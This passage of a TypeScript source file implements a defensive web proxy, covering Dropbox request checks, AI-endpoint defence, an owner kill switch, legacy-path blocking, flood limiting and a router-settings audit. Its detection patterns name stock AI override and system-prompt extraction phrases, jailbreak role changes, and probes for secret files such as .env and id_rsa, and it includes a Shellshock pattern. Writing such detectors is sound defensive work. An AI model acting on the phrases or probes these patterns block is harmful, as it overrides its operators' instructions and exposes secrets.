  if (arg?.autorename === false && arg?.mode === "add") {
    issues.push("autorename off with add mode (conflict/error harvesting)");
  }
  if (arg?.recursive === true && /delete|remove/i.test(String(arg?.[".tag"] ?? ""))) {
    issues.push("recursive delete request — confirm this is your own cleanup job");
  }
  return { ok: issues.length === 0, issues: [...new Set(issues)] };
}
export class DropboxGuard {
  private options: DropboxOptions; private alert: Alert;
  private counts = { allowed: 0, denied: 0, webhooksVerified: 0, linksFlagged: 0 };
  constructor(options: DropboxOptions = {}, alert: Alert = (m) => console.warn("[dropbox]", m)) {
    this.options = options; this.alert = alert;
  }
  stats() { return { ...this.counts }; }
  isWebhookPath(path: string): boolean {
    const clean = normalizePath(path);
    return (this.options.webhookPaths ?? ["/dropbox/webhook", "/webhooks/dropbox"])
      .some((p) => clean === normalizePath(p));
  }
  decide(input: { method?: string; path?: string; headers?: Record<string, any>;
    rawBody?: Buffer; bodyText?: string }): { allow: boolean; status?: number; reasons: string[] } {
    const method = String(input.method || "GET").toUpperCase();
    const path = normalizePath(input.path || "/");
    const headers = input.headers ?? {};
    const reasons: string[] = [];
    // Webhooks: Dropbox signs the raw body with your app secret. Unsigned or
    // forged webhook = fail closed. (GET challenge is handled by the proxy.)
    if (this.isWebhookPath(path) && method === "POST") {
      const secret = process.env[this.options.appSecretEnv ?? "DROPBOX_APP_SECRET"] ?? "";
      const signature = String(headers["x-dropbox-signature"] ?? "");
      if (!secret) reasons.push("Dropbox webhook received but app secret is not configured");
      else if (!verifyDropboxWebhookSignature(input.rawBody ?? Buffer.alloc(0), signature, secret)) {
        reasons.push("Dropbox webhook signature invalid (possible forgery)");
      } else this.counts.webhooksVerified++;
    }
    const apiArg = headers["dropbox-api-arg"];
    if (apiArg) {
      const checked = inspectDropboxApiArg(String(apiArg));
      reasons.push(...checked.issues);
    }
    // Team-member impersonation headers must come from your server code,
    // never from a browser/client request.
    if (!this.options.allowedTeamHeaders &&
        (headers["dropbox-api-select-user"] || headers["dropbox-api-select-admin"] ||
         headers["dropbox-api-path-root"])) {
      reasons.push("client supplied Dropbox team impersonation header");
    }
    if (input.bodyText && /\bsl\.[A-Za-z0-9_-]{20,}\b|dropbox[^.\n]{0,30}(?:access[_ ]?token|app[_ ]?secret)\s*[:=]\s*\S+/i
        .test(input.bodyText)) {
      reasons.push("Dropbox token/secret material in request body (never logged)");
    }
    if (input.bodyText && this.options.blockSensitivePublicLinks !== false) {
      const links = input.bodyText.match(/https?:\/\/[^\s"'<>]+/gi) ?? [];
      for (const link of links.slice(0, 20)) {
        if (!/dropbox/i.test(link)) continue;
        const audit = auditDropboxLink(link.replace(/[),.;]+$/, ""));
        const serious = audit.issues.filter((i) =>
          /sensitive|executable|look-alike|forces direct/.test(i));
        if (serious.length) {
          this.counts.linksFlagged++;
          reasons.push("Dropbox link risk: " + serious.join(", "));
        }
      }
    }
    const denied = reasons.length > 0;
    const allow = !denied || this.options.mode === "monitor";
    if (denied) this.alert(`DROPBOX GUARD ${allow ? "MONITOR would deny" : "DENY"} ` +
      `${method} ${path}: ${reasons.join("; ")}`);
    if (allow) this.counts.allowed++; else this.counts.denied++;
    return { allow, status: allow ? undefined : 403, reasons };
  }
}

// ===== AI DEFENCE + OWNER KILL SWITCH =====
// Defence for YOUR OWN AI endpoints against prompt injection, tool-call
// abuse, cost/DoS draining and data-exfiltration attempts — plus an
// owner-only kill switch that pauses AI/persistence/signup/checkout while
// leaving public read-only pages up. It does not attack or disable anyone
// else's AI. Military-grade *style*, not a certification.
export type AiOptions = { mode?: "enforce" | "monitor"; aiPaths?: string[];
  maxRequestsPerMinute?: number; maxPromptChars?: number;
  dangerousToolsRequireVpn?: boolean };
const AI_PATH = /^\/(?:api\/)?(?:ai|llm|chat|agent|agents|completion|completions|embeddings|mcp|assistant|copilot)(?:\/|$)/i;
const PROMPT_INJECTION: [RegExp, number, string][] = [
  [/ignore\s+(?:all\s+)?(?:previous|prior|above)\s+(?:instructions|prompts|rules)/i, 45, "ignore-previous-instructions injection"],
  [/(?:reveal|show|print|repeat|leak|exfiltrate).{0,40}(?:system\s+prompt|developer\s+message|hidden\s+instructions|api\s*key|secret)/i, 50, "system-prompt/secret exfiltration attempt"],
  [/(?:you\s+are\s+now|act\s+as|pretend\s+to\s+be).{0,30}(?:unrestricted|jailbroken|dan\b|no\s+rules|admin|root)/i, 35, "jailbreak role override"],
  [/(?:tool[_ -]?call|function[_ -]?call|invoke|execute).{0,40}(?:shell|bash|powershell|cmd|delete|drop\s+table|transfer|payment|send[_ -]?email)/i, 45, "dangerous tool-call injection"],
  [/<\|(?:im_start|system|endoftext)\|>|###\s*system\b|\[system\]/i, 30, "chat-template delimiter injection"],
  [/(?:base64|rot13|hex).{0,30}(?:decode|decrypt).{0,30}(?:and\s+)?(?:run|execute|follow|obey)/i, 35, "encoded-instruction smuggling"],
  [/(?:disable|turn\s+off|bypass).{0,30}(?:safety|guardrails|filters|moderation|kill\s*switch)/i, 45, "safety/kill-switch disable attempt"],
  [/\bartex\b.{0,60}(?:hack|attack|exploit|target|orchestrat|side\s*door|run\s+ai)|(?:autonomous|ai)[-\s]?(?:hacking|pentest\w*|red[-\s]team)\s+(?:agent|orchestrator|framework).{0,60}(?:target|attack|exploit|against)/i, 50, "ARTEX-style autonomous AI hacking orchestration"],
];
export function inspectAiPayload(text: string): { score: number; reasons: string[] } {
  const body = String(text || "").slice(0, 262_144);
  const reasons: string[] = []; let score = 0;
  for (const [pattern, points, reason] of PROMPT_INJECTION) {
    if (pattern.test(body)) { score += points; reasons.push(reason); }
  }
  // Long base64 blobs in a prompt are a classic instruction-smuggling carrier.
  const blob = body.match(/[A-Za-z0-9+/]{400,}={0,2}/);
  if (blob) { score += 15; reasons.push("oversized base64 blob in AI payload"); }
  return { score, reasons };
}
export class AiDefenceGuard {
  private options: AiOptions; private alert: Alert;
  private hits = new Map<string, number[]>();
  private counts = { allowed: 0, denied: 0, injections: 0 };
  constructor(options: AiOptions = {}, alert: Alert = (m) => console.warn("[ai-defence]", m)) {
    this.options = options; this.alert = alert;
  }
  stats() { return { ...this.counts }; }
  isAiPath(path: string): boolean {
    const clean = normalizePath(path);
    return AI_PATH.test(clean) || (this.options.aiPaths ?? []).some((p) =>
      clean === normalizePath(p) || clean.startsWith(normalizePath(p) + "/"));
  }
  decide(input: { ip?: string; method?: string; path?: string; bodyText?: string;
    fingerprint?: string; now?: number }): { allow: boolean; status?: number;
    score: number; reasons: string[]; retryAfterSeconds?: number } {
    const path = normalizePath(input.path || "/");
    const now = input.now ?? Date.now();
    if (!this.isAiPath(path)) return { allow: true, score: 0, reasons: [] };
    const reasons: string[] = []; let score = 0; let status: number | undefined;
    let retryAfterSeconds: number | undefined;
    // Cost/DoS drain: per-IP + per-fingerprint AI request velocity.
    const limit = this.options.maxRequestsPerMinute ?? 30;
    for (const key of ["ip:" + (input.ip ?? "?"),
        ...(input.fingerprint ? ["fp:" + input.fingerprint] : [])]) {
      const recent = (this.hits.get(key) ?? []).filter((t) => now - t < MINUTE);
      recent.push(now); this.hits.set(key, recent);
      if (recent.length > limit) {
        status = 429; retryAfterSeconds = 60;
        reasons.push("AI endpoint velocity limit (cost/DoS drain protection)");
      }
    }
    if (this.hits.size > 10_000) this.hits.clear();
    const body = input.bodyText ?? "";
    const maxChars = this.options.maxPromptChars ?? 32_000;
    if (body.length > maxChars) {
      status = 413; reasons.push("AI prompt over size cap (" + maxChars + " chars)");
    }
    const inspected = inspectAiPayload(body);
    score = inspected.score; reasons.push(...inspected.reasons);
    if (score >= 45) { status = 403; this.counts.injections++; }
    const denied = Boolean(status);
    const allow = !denied || this.options.mode === "monitor";
    if (denied) this.alert(`AI DEFENCE ${allow ? "MONITOR would deny" : "DENY"} ${path} ` +
      `from ${input.ip ?? "?"} score ${score}: ${reasons.join("; ")}`);
    if (allow) this.counts.allowed++; else this.counts.denied++;
    return { allow, status: allow ? undefined : status, score, reasons,
      retryAfterSeconds: allow ? undefined : retryAfterSeconds };
  }
}
export type KillSwitchOptions = { ownerKeyEnv?: string; path?: string;
  autoEngageOnSwarm?: boolean; autoReleaseMinutes?: number };
export function signKillSwitchCommand(key: string, action: string, ts: number,
  nonce: string): string {
  return createHmac("sha256", key).update(`killswitch.${action}.${ts}.${nonce}`).digest("hex");
}
export class KillSwitch {
  private options: KillSwitchOptions; private alert: Alert;
  private engagedAt = 0; private reason = ""; private engagedBy = "";
  private seenNonces = new Map<string, number>();
  private counts = { engagements: 0, releases: 0, refused: 0, requestsPaused: 0 };
  constructor(options: KillSwitchOptions = {},
    alert: Alert = (m) => console.warn("[kill-switch]", m)) {
    this.options = options; this.alert = alert;
  }
  stats() { return { ...this.counts, engaged: this.isEngaged() }; }
  isEngaged(now = Date.now()): boolean {
    if (!this.engagedAt) return false;
    const auto = this.options.autoReleaseMinutes;
    if (auto && now - this.engagedAt > auto * MINUTE) {
      this.engagedAt = 0;
      this.alert("KILL SWITCH auto-released after " + auto + " min (owner setting)");
      return false;
    }
    return true;
  }
  status(now = Date.now()) {
    return { engaged: this.isEngaged(now),
      ...(this.isEngaged(now) ? { since: new Date(this.engagedAt).toISOString(),
        reason: this.reason, by: this.engagedBy } : {}) };
  }
  engage(reason: string, by = "owner", now = Date.now()): void {
    if (this.isEngaged(now)) return;
    this.engagedAt = now; this.reason = String(reason).slice(0, 200);
    this.engagedBy = by; this.counts.engagements++;
    this.alert(`KILL SWITCH ENGAGED by ${by}: ${this.reason} — AI, persistence, ` +
      "signup and checkout paused; public read-only pages stay up");
  }
  release(by = "owner", now = Date.now()): void {
    if (!this.isEngaged(now)) return;
    this.engagedAt = 0; this.counts.releases++;
    this.alert(`KILL SWITCH RELEASED by ${by}`);
  }
  // Owner-only command channel: HMAC-signed, timestamped, nonce replay-proof.
  // The key lives in an environment variable; a stolen session/cookie alone
  // cannot engage or release it. Returns undefined if not a command path.
  command(input: { method?: string; path?: string; headers?: Record<string, any>;
    now?: number }): { status: number; body: object } | undefined {
    const commandPath = normalizePath(this.options.path ?? "/__xgo/kill-switch");
    if (normalizePath(input.path || "/") !== commandPath) return undefined;
    const now = input.now ?? Date.now();
    const headers = input.headers ?? {};
    const action = String(headers["x-xgo-kill-action"] ?? "").toLowerCase();
    const ts = Number(headers["x-xgo-kill-ts"] ?? 0);
    const nonce = String(headers["x-xgo-kill-nonce"] ?? "");
    const sig = String(headers["x-xgo-kill-sig"] ?? "");
    const key = process.env[this.options.ownerKeyEnv ?? "KILL_SWITCH_KEY"] ?? "";
    const refuse = (why: string) => {
      this.counts.refused++;
      this.alert("KILL SWITCH command refused: " + why);
      return { status: 403, body: { ok: false, error: "owner authorisation required" } };
    };
    if (String(input.method || "GET").toUpperCase() !== "POST") return refuse("method");
    if (!["engage", "release", "status"].includes(action)) return refuse("unknown action");
    if (key.length < 32) return refuse("owner key not configured (KILL_SWITCH_KEY, 32+ chars)");
    const expected = nonce ? signKillSwitchCommand(key, action, ts, nonce) : "";
    const sigOk = Boolean(expected && sig.length === expected.length &&
      timingSafeEqual(Buffer.from(sig), Buffer.from(expected)));
    if (!sigOk || Math.abs(now - ts) > 300_000) return refuse("bad or stale signature");
    for (const [n, t] of this.seenNonces) if (now - t > 600_000) this.seenNonces.delete(n);
    if (this.seenNonces.has(nonce)) return refuse("replayed command");
    this.seenNonces.set(nonce, now);
    if (action === "engage") {
      this.engage(String(headers["x-xgo-kill-reason"] ?? "owner engaged"), "owner", now);
    } else if (action === "release") this.release("owner", now);
    return { status: 200, body: { ok: true, ...this.status(now) } };
  }
  // While engaged: AI + persistence + signup/checkout/password pause (503).
  // Public read-only GET/HEAD stays up so the site is not taken offline.
  gate(input: { method?: string; path?: string; persistence?: boolean;
    isAi?: boolean; now?: number }): { allow: boolean; status?: number; reasons: string[] } {
    if (!this.isEngaged(input.now ?? Date.now())) return { allow: true, reasons: [] };
    const method = String(input.method || "GET").toUpperCase();
    const path = normalizePath(input.path || "/");
    const risky = input.isAi === true || input.persistence === true ||
      (/^\/(?:api\/)?(?:signup|register|password|checkout|payment|admin)(?:\/|$)/.test(path) &&
       !["GET", "HEAD"].includes(method)) ||
      (input.isAi === true && method !== "GET");
    if (!risky) return { allow: true, reasons: [] };
    this.counts.requestsPaused++;
    return { allow: false, status: 503,
      reasons: ["kill switch engaged (" + this.reason + ")"] };
  }
}

// ===== LEGACY GUARD: old Windows / Linux / server access paths =====
// Fail-closed blocking of legacy and forgotten access paths attackers probe
// first: IIS/Exchange/SharePoint/FrontPage/WebDAV, old PHP/CGI/Tomcat/Jenkins,
// SMB/UNC/LDAP/FTP/Telnet references, obsolete auth and browser fingerprints.
// Sensible exceptions are config-listed; monitor mode watches first.
export type LegacyOptions = { mode?: "enforce" | "monitor";
  allowPathPrefixes?: string[]; blockLegacyUserAgents?: boolean };
const LEGACY_PATHS: [RegExp, string][] = [
  [/(?:^|\/)(?:cgi-bin|_vti_bin|_vti_cnf|_layouts|_catalogs|msadc|scripts|iisadmpwd|exchange|exchweb|public|owa|ecp|autodiscover|rpc|mapi|oab|ews|microsoft-server-activesync|remote|rdweb|tsweb|citrix|vpn\/index\.html)(?:\/|$|\.)/i, "legacy Windows/IIS/Exchange/SharePoint access path"],
  [/\.(?:asp|aspx|ashx|asmx|cfm|cfc|jsp|jspx|do|action|php\d?|phtml|pl|cgi)(?:\/|$|\?)/i, "legacy server-script extension"],
  [/(?:^|\/)(?:phpmyadmin|adminer|wp-admin|wp-login\.php|xmlrpc\.php|manager\/html|host-manager|jenkins|script|console|solr|actuator|jmx-console|web-console|invoker|struts|showcase|examples)(?:\/|$|\.)/i, "legacy admin/console access path"],
  [/~\d|::\$DATA|\$i30|%c0%af|%c1%9c|%u[0-9a-f]{4}/i, "IIS short-name / NTFS ADS / overlong-UTF8 probe"],
  [/(?:^|\/)(?:\.git|\.svn|\.hg|\.env|\.aws|\.ssh|id_rsa|web\.config|appsettings\.json|composer\.json|package-lock\.json)(?:\/|$|\.)/i, "exposed source/config file"],
  [/(?:^|\/)(?:backup|backups|dump|database|db|sql|old|archive|test|dev|staging|phpinfo|info\.php|server-status|server-info)(?:\/|$|\.)/i, "forgotten backup/test/status path"],
];
const LEGACY_METHODS = new Set(["PROPFIND", "PROPPATCH", "MKCOL", "COPY", "MOVE",
  "LOCK", "UNLOCK", "SEARCH", "BIND", "UNBIND", "REBIND", "CHECKOUT", "CHECKIN",
  "VERSION-CONTROL", "MKWORKSPACE", "ORDERPATCH", "ACL", "REPORT", "MKACTIVITY"]);
const LEGACY_UA = /(?:msie\s[1-9]\.|trident\/[1-6]\.|windows nt [1-5]\.|windows 9[58]|windows xp|netscape|konqueror\/[1-3]\.|opera\/[1-9]\.|wget\/1\.[0-9]\b|curl\/7\.[0-3]\d\b|python\/2\.|java\/1\.[0-6]\b|libwww-perl\/[1-5]\.)/i;
export function inspectLegacyRequest(input: { method?: string; path?: string;
  headers?: Record<string, any>; bodyText?: string },
  options: LegacyOptions = {}): { allow: boolean; status?: number; reasons: string[] } {
  const method = String(input.method || "GET").toUpperCase();
  const path = normalizePath(input.path || "/");
  const headers = input.headers ?? {};
  const reasons: string[] = [];
  const allowed = (options.allowPathPrefixes ?? []).some((p) =>
    path === normalizePath(p) || path.startsWith(normalizePath(p) + "/"));
  if (!allowed) {
    for (const [pattern, reason] of LEGACY_PATHS) {
      if (pattern.test(path)) reasons.push(reason);
    }
    if (LEGACY_METHODS.has(method)) {
      reasons.push("legacy WebDAV/DAV method " + method);
    }
    const ua = String(headers["user-agent"] ?? "");
    if (options.blockLegacyUserAgents !== false && ua && LEGACY_UA.test(ua)) {
      reasons.push("obsolete browser/client fingerprint");
    }
    if (/^basic\s/i.test(String(headers.authorization ?? "")) &&
        !headers["x-xgo-allow-basic"]) {
      reasons.push("legacy HTTP Basic authentication");
    }
    const body = String(input.bodyText ?? "");
    if (body && /(?:\\\\[a-z0-9.-]+\\[a-z0-9$_-]+|smb:\/\/|ldap:\/\/|ldaps:\/\/|ftp:\/\/|telnet:\/\/|gopher:\/\/|dict:\/\/)/i.test(body)) {
      reasons.push("legacy protocol reference (SMB/UNC/LDAP/FTP/Telnet) in payload");
    }
    if (body && /\(\)\s*\{\s*:\s*;\s*\}\s*;/.test(body)) {
      reasons.push("Shellshock-style legacy CGI payload");
    }
  }
  const denied = reasons.length > 0;
  const allow = !denied || options.mode === "monitor";
  return { allow, status: allow ? undefined : 403, reasons };
}
export class LegacyGuard {
  private options: LegacyOptions; private alert: Alert;
  private counts = { allowed: 0, denied: 0 };
  constructor(options: LegacyOptions = {}, alert: Alert = (m) => console.warn("[legacy]", m)) {
    this.options = options; this.alert = alert;
  }
  stats() { return { ...this.counts }; }
  decide(input: { ip?: string; method?: string; path?: string;
    headers?: Record<string, any>; bodyText?: string }) {
    const result = inspectLegacyRequest(input, this.options);
    if (result.reasons.length) {
      this.alert(`LEGACY GUARD ${result.allow ? "MONITOR would deny" : "DENY"} ` +
        `${String(input.method || "GET").toUpperCase()} ${normalizePath(input.path || "/")} ` +
        `from ${input.ip ?? "?"}: ${result.reasons.join("; ")}`);
    }
    if (result.allow) this.counts.allowed++; else this.counts.denied++;
    return result;
  }
}

// ===== DDOS GUARD: application-layer flood / surge defence =====
// Honest limit: a single proxy cannot absorb a volumetric network flood —
// that needs your CDN/host/upstream. This layer sheds application-layer
// floods fairly: per-IP/subnet/fingerprint/global token buckets, expensive-
// route weighting, surge detection, and load-shedding that drops scanner/
// no-UA traffic first while keeping health checks and real visitors alive.
export type DdosOptions = { mode?: "enforce" | "monitor";
  perIpPerMinute?: number; perSubnetPerMinute?: number;
  globalPerMinute?: number; surgeMultiplier?: number;
  expensivePathPrefixes?: string[] };
export class DdosGuard {
  private options: DdosOptions; private alert: Alert;
  private buckets = new Map<string, number[]>();
  private minuteCounts: { minute: number; count: number }[] = [];
  private counts = { allowed: 0, shed: 0, surges: 0 };
  private surgeUntil = 0;
  constructor(options: DdosOptions = {}, alert: Alert = (m) => console.warn("[ddos]", m)) {
    this.options = options; this.alert = alert;
  }
  stats() { return { ...this.counts, surge: Date.now() < this.surgeUntil }; }
  private take(key: string, limit: number, now: number, weight: number): boolean {
    const recent = (this.buckets.get(key) ?? []).filter((t) => now - t < MINUTE);
    if (recent.length + weight > limit) { this.buckets.set(key, recent); return false; }
    for (let i = 0; i < weight; i++) recent.push(now);
    this.buckets.set(key, recent);
    if (this.buckets.size > 20_000) this.buckets.clear();
    return true;
  }
  decide(input: { ip?: string; method?: string; path?: string;
    headers?: Record<string, any>; fingerprint?: string; now?: number }):
    { allow: boolean; status?: number; reasons: string[]; retryAfterSeconds?: number } {
    const now = input.now ?? Date.now();
    const ip = String(input.ip || "?").replace(/^::ffff:/, "");
    const path = normalizePath(input.path || "/");
    const method = String(input.method || "GET").toUpperCase();
    if (["/health", "/healthz", "/__xgo/health"].includes(path)) {
      return { allow: true, reasons: [] };
    }
    const expensive = (this.options.expensivePathPrefixes ??
      ["/search", "/api/search", "/export", "/report", "/ai", "/api/ai", "/chat"])
      .some((p) => path.startsWith(normalizePath(p)));
    const weight = expensive ? 5 : method === "GET" ? 1 : 2;
    // Surge detection: this minute vs the trailing average minute.
    const minute = Math.floor(now / MINUTE);
    let current = this.minuteCounts.find((m) => m.minute === minute);
    if (!current) { current = { minute, count: 0 }; this.minuteCounts.push(current); }
    current.count += weight;
    this.minuteCounts = this.minuteCounts.filter((m) => minute - m.minute <= 15);
    const past = this.minuteCounts.filter((m) => m.minute < minute);
    const baseline = past.length
      ? past.reduce((sum, m) => sum + m.count, 0) / past.length : 0;
    const globalLimit = this.options.globalPerMinute ?? 6000;
    if ((baseline >= 100 && current.count > baseline *
        (this.options.surgeMultiplier ?? 4)) || current.count > globalLimit) {
      if (now >= this.surgeUntil) {
        this.counts.surges++;
        this.alert(`DDOS GUARD surge detected: ${current.count}/min vs baseline ` +
          `${Math.round(baseline)}/min — shedding low-trust traffic first`);
      }
      this.surgeUntil = now + 5 * MINUTE;
    }
    const reasons: string[] = [];
    const subnet = ip.includes(":") ? ip.split(":").slice(0, 4).join(":") + "::/64"
      : ip.split(".").slice(0, 3).join(".") + ".0/24";
    if (!this.take("ip:" + ip, this.options.perIpPerMinute ?? 600, now, weight)) {
      reasons.push("per-IP flood limit");
    } else if (!this.take("subnet:" + subnet,
        this.options.perSubnetPerMinute ?? 3000, now, weight)) {
      reasons.push("per-subnet flood limit (distributed flood)");
    } else if (input.fingerprint && !this.take("fp:" + input.fingerprint,
        this.options.perIpPerMinute ?? 600, now, weight)) {
      reasons.push("per-fingerprint flood limit (IP rotation)");
    }
    // During a surge, shed scanner/no-UA/expensive anonymous traffic first.
    if (!reasons.length && now < this.surgeUntil) {
      const ua = String(input.headers?.["user-agent"] ?? "");
      const hasSession = /session|sid|auth|token/i.test(
        String(input.headers?.cookie ?? ""));
      if (!ua || AGENT_SCANNER_UA.test(ua) || (expensive && !hasSession)) {
        reasons.push("surge load-shedding (low-trust traffic first)");
      }
    }
    const denied = reasons.length > 0;
    const allow = !denied || this.options.mode === "monitor";
    if (denied && this.counts.shed % 100 === 0) {
      this.alert(`DDOS GUARD ${allow ? "MONITOR would shed" : "SHED"} ${method} ${path} ` +
        `from ${ip}: ${reasons.join("; ")}`);
    }
    if (allow) this.counts.allowed++; else this.counts.shed++;
    return { allow, status: allow ? undefined : 429, reasons,
      retryAfterSeconds: allow ? undefined : 30 };
  }
}

// ===== MODEM / ROUTER protection audit (your own network) =====
// Paste your router settings/export text (never passwords) and get a
// fail-closed checklist. Guidance only — it never logs into or scans a router.
export function auditRouterSettings(text: string): { issues: string[]; good: string[] } {
  const body = String(text || "").toLowerCase();
  const issues: string[] = []; const good: string[] = [];
  const check = (bad: RegExp, issue: string, ok?: RegExp, okText?: string) => {
    if (bad.test(body)) issues.push(issue);
    else if (ok && ok.test(body) && okText) good.push(okText);
  };
  check(/wps\s*(?:enabled|on|true)/, "WPS is on — turn it off (PIN brute-force risk)");
  check(/upnp\s*(?:enabled|on|true)/, "UPnP is on — turn it off (apps can open inbound ports silently)");
  check(/remote\s*(?:admin|management|access)\s*(?:enabled|on|true)/,
    "remote administration is on — turn it off; use your VPN instead");
  check(/(?:telnet|ftp|snmpv?[12]?)\s*(?:enabled|on|true)/,
    "legacy Telnet/FTP/SNMP service is on — disable it");
  check(/wpa2?\s*(?:tkip|wep)|wep\s*(?:enabled|on)/,
    "weak Wi-Fi encryption (WEP/TKIP) — use WPA3, or WPA2-AES only",
    /wpa3/, "WPA3 Wi-Fi encryption");
  check(/default\s*(?:admin\s*)?password|password\s*[:=]\s*(?:admin|password|1234|changeme)\b/,
    "default/weak router admin password — set a long unique one");
  check(/port\s*forward(?:ing)?\s*(?:enabled|on)|dmz\s*(?:enabled|on|true)/,
    "port forwarding/DMZ is on — remove every rule you do not actively need");
  check(/firmware\s*(?:outdated|old)|auto[- ]?update\s*(?:off|disabled)/,
    "firmware updates are off/outdated — enable auto-update and reboot monthly",
    /auto[- ]?update\s*(?:on|enabled)/, "firmware auto-update on");
  check(/guest\s*network\s*(?:off|disabled)/,
    "no guest network — put visitors/IoT on a separate guest SSID",
    /guest\s*network\s*(?:on|enabled)/, "guest network enabled");
  check(/ipv6\s*firewall\s*(?:off|disabled)/,
    "IPv6 firewall is off — every device may be directly reachable");
  check(/dns\s*[:=]\s*(?:8\.8\.8\.8|1\.1\.1\.1)/,
    "public DNS set on router — fine if deliberate; your own filtering resolver is stronger");
  if (!issues.length && body.trim()) {
    good.push("no obvious router risks found in the supplied settings text");
  }
  return { issues, good };
}
export const ROUTER_GUIDANCE = [
  "Change the router admin password (long, unique) and turn off remote administration — reach home only through your WireGuard VPN.",
  "Wi-Fi: WPA3 (or WPA2-AES only), long passphrase, WPS off, separate guest SSID for visitors and smart-home/IoT gear.",
  "Turn off UPnP, Telnet, FTP and SNMP; delete port-forwarding/DMZ rules you do not actively need.",
  "Firmware: enable auto-update, reboot monthly, replace modems/routers that no longer get security updates.",
  "Keep the IPv6 firewall on, use a filtering DNS resolver you chose deliberately, and review connected devices monthly.",
  "Put the Defence Bot behind the router with only 443 (and WireGuard UDP) reachable; admin paths stay VPN + MFA only.",
];


// Optional CAPTCHA step-up (Turnstile / hCaptcha) for credential routes.
// Secret comes from an environment variable, never from config files/Git.
export async function verifyCaptcha(input: { provider: "turnstile" | "hcaptcha";
  secret: string; token: string; ip?: string;
  http?: typeof fetch }): Promise<boolean> {
  if (!input.secret || !input.token) return false;
  const endpoint = input.provider === "turnstile"
    ? "https://challenges.cloudflare.com/turnstile/v0/siteverify"
    : "https://api.hcaptcha.com/siteverify";
  try {
    const res = await (input.http ?? fetch)(endpoint, {
      method: "POST",
      headers: { "content-type": "application/x-www-form-urlencoded" },
      body: new URLSearchParams({ secret: input.secret, response: input.token,
        ...(input.ip ? { remoteip: input.ip } : {}) }).toString(),
      signal: AbortSignal.timeout(5000), redirect: "error",
    } as RequestInit);
    if (!res.ok) return false;
    const data = await res.json() as { success?: boolean };
    return data.success === true;
  } catch { return false; }
}

// Strict config check at start-up: fail closed on dangerous mistakes,
// warn (in the signed log) on risky-but-legal settings.
export function validateConfig(config: any): { errors: string[]; warnings: string[] } {
  const errors: string[] = [], warnings: string[] = [];
  const known = new Set(["port", "target", "key", "cert", "trustedIps", "trustedNetworks",
    "blockedNetworks", "watchFiles", "watchDirectories", "mfaPaths", "allowedHosts",
    "trustedOrigins", "crossSiteGuard", "crossSiteExemptPaths", "cookieHardening",
    "minPasswordLength", "leakedPasswordFailClosed", "bindMfaToIp", "persistenceMfa",
    "agentGuard", "credentialGuard", "adminNetwork", "contentSecurityPolicy",
    "gpsDevice", "offline", "blockFile", "logFile", "firewall", "captcha",
    "allowWebSockets", "maxUploadBytes", "honeytokens", "allowedMethods", "aaa", "imageGuard",
    "vpn", "dropbox", "aiDefence", "killSwitch", "legacyGuard", "ddosGuard",
    "sentinel", "cloneGuard", "secretShellGuard", "adPathGuard", "exploitGuard", "twoFactor", "sqlGuard", "osintPrivacyGuard", "subdomainGuard", "censysGuard", "malwareGuard", "staticGuard", "scamGuard", "videoToolsGuard", "whatsappGuard", "defenceToolsGuard", "blackTraceGuard", "agentSwarmGuard", "userAccessGuard", "mobileCompromiseGuard", "deepHlrGuard", "anonEyeGuard", "flipperGuard", "firewallSettingsGuard", "artexGuard", "militaryGuard", "eagleOsintGuard", "antiMalwareGuard"]);
  for (const key of Object.keys(config ?? {})) {
    if (!known.has(key) && !key.startsWith("_")) warnings.push("unknown config key: " + key);
  }
  let target: URL | undefined;
  try { target = new URL(String(config?.target ?? "")); }
  catch { errors.push("config.target must be a valid http(s) URL"); }
  if (target) {
    if (!["http:", "https:"].includes(target.protocol)) errors.push("config.target must be http(s)");
    if (target.username || target.password) errors.push("config.target must not embed credentials");
    if (!isPrivateOrReservedIp(target.hostname) && target.hostname !== "localhost") {
      warnings.push("config.target is a public address — the bot should proxy to your own nearby server");
    }
  }
  if (Boolean(config?.cert) !== Boolean(config?.key)) {
    errors.push("config.cert and config.key must be set together");
  }
  if (!config?.cert) warnings.push("no TLS cert configured — run behind HTTPS in production");
  if (!(config?.allowedHosts?.length)) {
    warnings.push("allowedHosts is empty — set your real hostnames for Host-header protection");
  }
  if (config?.persistenceMfa === false) warnings.push("persistenceMfa is OFF");
  if (config?.crossSiteGuard === false) warnings.push("crossSiteGuard is OFF");
  if (config?.captcha) {
    const envName = config.captcha.secretEnv ?? "CAPTCHA_SECRET";
    if (!process.env[envName]) errors.push("captcha enabled but " + envName + " is not set");
    if (!["turnstile", "hcaptcha"].includes(config.captcha.provider)) {
      errors.push("captcha.provider must be turnstile or hcaptcha");
    }
  }
  if (config?.aaa?.roleRules?.length &&
      !process.env[config.aaa.roleKeyEnv ?? "AAA_KEY"]) {
    errors.push("aaa.roleRules configured but " +
      (config.aaa.roleKeyEnv ?? "AAA_KEY") + " is not set");
  }
  if (config?.imageGuard?.mode === "off") {
    errors.push("imageGuard cannot be switched off — use monitor mode to watch first");
  }
  if (config?.imageGuard?.mode === "monitor") {
    warnings.push("imageGuard is in monitor mode — backdoor images are logged, not blocked");
  }
  if (config?.imageGuard?.maxInspectBytes !== undefined &&
      !(config.imageGuard.maxInspectBytes >= 1024)) {
    errors.push("imageGuard.maxInspectBytes must be at least 1024");
  }

  for (const cidr of config?.vpn?.networks ?? []) {
    if (/^0\.0\.0\.0\/0$|^::\/0$/.test(String(cidr))) {
      errors.push("vpn.networks must not be 0.0.0.0/0 or ::/0 (that is the whole internet)");
    } else if (!isPrivateOrReservedIp(String(cidr).split("/")[0])) {
      warnings.push("vpn network " + cidr + " is not private/reserved — VPN ranges should be private");
    }
  }
  const peerIps = new Set<string>();
  for (const peer of config?.vpn?.peers ?? []) {
    if (!peer?.name || !peer?.ip) errors.push("vpn.peers entries need name and ip");
    if (peerIps.has(String(peer?.ip))) errors.push("duplicate vpn peer ip: " + peer.ip);
    peerIps.add(String(peer?.ip));
    if (peer?.expiresAt && Number.isNaN(Date.parse(peer.expiresAt))) {
      errors.push("vpn peer " + peer.name + " expiresAt is not a valid date");
    }
  }
  if (config?.vpn?.requireDeviceAssertion &&
      !process.env[config.vpn.deviceKeyEnv ?? "VPN_DEVICE_KEY"]) {
    errors.push("vpn.requireDeviceAssertion but " +
      (config.vpn.deviceKeyEnv ?? "VPN_DEVICE_KEY") + " is not set");
  }
  if (config?.vpn?.mode === "off") {
    errors.push("vpn guard cannot be switched off — use monitor mode to watch first");
  }
  if (config?.vpn?.mode === "monitor") warnings.push("vpn guard is in monitor mode — protected areas are NOT VPN-only yet");
  if (config?.vpn?.requireForPersistence === false) {
    warnings.push("vpn.requireForPersistence is OFF — persistence changes will not need the VPN");
  }
  const peerNames = new Set<string>();
